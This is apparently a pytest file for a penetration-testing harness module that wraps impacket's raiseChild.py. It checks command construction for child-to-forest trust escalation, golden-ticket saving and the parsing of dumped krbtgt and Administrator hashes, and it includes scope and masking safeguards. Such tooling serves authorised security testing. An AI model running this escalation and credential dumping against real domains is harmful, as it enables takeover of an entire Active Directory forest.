"""Unit tests for the trust_abuse tool module (impacket raiseChild.py, dump path).

Every flag and output line is checked against the shape verified live against impacket v0.13.1
raiseChild.py in turboharness-runner-1 (see the module docstring)."""

from __future__ import annotations

import pytest
from pydantic import ValidationError

from turboharness.policy.scope import ActionClass
from turboharness.tools import trust_abuse as ta

NT = "11112222333344445555666677778888"
AES = "a" * 64


def _req(**over):
    base = dict(domain="dev.corp.example", username="childadmin", password="Child-DA-P@ss!")
    base.update(over)
    return ta.TrustAbuseRequest(**base)


def test_argv_default_password_path():
    argv = ta.build_argv(_req())
    assert argv[0] == "raiseChild.py"
    assert argv[1:3] == ["-targetRID", "500"]
    # password rides the positional, which is the last element; there is no -p and no -dc-ip
    assert argv[-1] == "dev.corp.example/childadmin:Child-DA-P@ss!"
    assert "-dc-ip" not in argv and "-p" not in argv


def test_argv_hashes_and_custom_rid():
    argv = ta.build_argv(_req(password=None, nt_hash=NT, target_rid="1104"))
    assert argv[1:3] == ["-targetRID", "1104"]
    assert "-hashes" in argv
    assert argv[argv.index("-hashes") + 1] == f"{ta._BLANK_LM}:{NT}"
    # no password in the positional on the hash path
    assert argv[-1] == "dev.corp.example/childadmin"


def test_argv_aeskey_and_ticket_path():
    argv = ta.build_argv(_req(password=None, aes_key=AES, ticket_path="golden.ccache"))
    assert "-aesKey" in argv and argv[argv.index("-aesKey") + 1] == AES
    assert "-w" in argv and argv[argv.index("-w") + 1] == "golden.ccache"


def test_the_ticket_file_is_a_bare_name_and_is_always_asked_for():
    """raiseChild writes -w relative to its working directory (the job's workspace, which is
    shredded). A name carrying a directory -- "../../x.ccache" passed the old check -- would put a
    usable golden ticket outside it."""
    for bad in ("../../x.ccache", "/work/golden.ccache", "dir/golden.ccache", "golden", ".golden.ccache"):
        with pytest.raises(ValidationError):
            _req(ticket_path=bad)
    spec = ta.TrustAbuseSpec(domain="child.corp.example", username="Administrator",
                             credential_id="loot-1", dc_ip="10.0.0.10")
    assert spec.ticket_path == "forest_golden.ccache"  # every run saves the ticket for the depot


def test_parse_labels_the_golden_ticket_from_what_raisechild_prints():
    out = ta.parse_trust_abuse(
        "[*] Raising child domain DEV\n[*] dev.corp.example Enterprise Admin SID is: S-1-5-21-1-2-3-519\n"
        "[*] Forest FQDN is: corp.example\n[*] Target User account name is Administrator\n"
        "[*] Saving golden ticket into forest_golden.ccache\n")
    assert out["forest"] == "corp.example" and out["target"] == "Administrator"
    assert ta.parse_trust_abuse("nothing here")["forest"] == ""


def test_mask_stars_the_secret():
    cmd = ta.render_command(_req())
    assert "Child-DA-P@ss!" not in cmd and "********" in cmd
    cmd_h = ta.render_command(_req(password=None, nt_hash=NT))
    assert NT not in cmd_h and "********" in cmd_h


def test_target_exec_is_refused():
    with pytest.raises(ValueError, match="target_exec"):
        _req(target_exec="10.0.0.9")


def test_one_secret_enforced():
    with pytest.raises(ValueError, match="exactly one"):
        ta.TrustAbuseRequest(domain="dev.corp.example", username="a")  # no secret
    with pytest.raises(ValueError, match="exactly one"):
        _req(nt_hash=NT)  # password AND nt_hash
    with pytest.raises(ValueError, match="lm_hash only pairs"):
        _req(lm_hash=ta._BLANK_LM)  # password present (one secret) but lm without nt


def test_unknown_field_rejected():
    with pytest.raises(ValueError):
        ta.TrustAbuseRequest(domain="dev.corp.example", username="a", password="x", extra="nope")


def test_action_class_is_intrusive():
    assert _req().action_class() is ActionClass.intrusive


# the exact lines raiseChild prints: DOMAIN/user:rid:lm:nt::: (stdout) + the EA SID marker (stderr)
SAMPLE = (
    "[*] Raising dev.corp.example to corp.example\n"
    "[*] dev.corp.example Enterprise Admin SID is: S-1-5-21-1111111111-2222222222-3333333333-519\n"
    "[*] Getting credentials for dev.corp.example\n"
    f"dev.corp.example/krbtgt:502:{ta._BLANK_LM}:aaaabbbbccccddddeeeeffff00001111:::\n"
    "[*] Getting credentials for corp.example\n"
    f"corp.example/krbtgt:502:{ta._BLANK_LM}:bbbbccccddddeeeeffff000011112222:::\n"
    "[*] Target User account name is Administrator\n"
    f"corp.example/Administrator:500:{ta._BLANK_LM}:99998888777766665555444433332222:::\n"
)


def test_parse_pulls_dumped_hashes_and_ea_marker():
    out = ta.parse_trust_abuse(SAMPLE)
    assert out["enterprise_admin"] is True
    accounts = {(d["realm"], d["account"], d["rid"]) for d in out["dumped"]}
    assert ("corp.example", "Administrator", "500") in accounts
    assert ("corp.example", "krbtgt", "502") in accounts
    assert ("dev.corp.example", "krbtgt", "502") in accounts
    admin = next(d for d in out["dumped"] if d["account"] == "Administrator")
    assert admin["nt_hash"] == "99998888777766665555444433332222"


def test_parse_skips_machine_accounts_and_dedups():
    text = (
        f"corp.example/WS01$:1105:{ta._BLANK_LM}:{NT}:::\n"
        f"corp.example/Administrator:500:{ta._BLANK_LM}:{NT}:::\n"
        f"corp.example/Administrator:500:{ta._BLANK_LM}:{NT}:::\n"
    )
    out = ta.parse_trust_abuse(text)
    assert [d["account"] for d in out["dumped"]] == ["Administrator"]
    assert out["enterprise_admin"] is False


def test_parse_ignores_noise():
    assert ta.parse_trust_abuse("nothing here\n[*] just a log line\n")["dumped"] == []
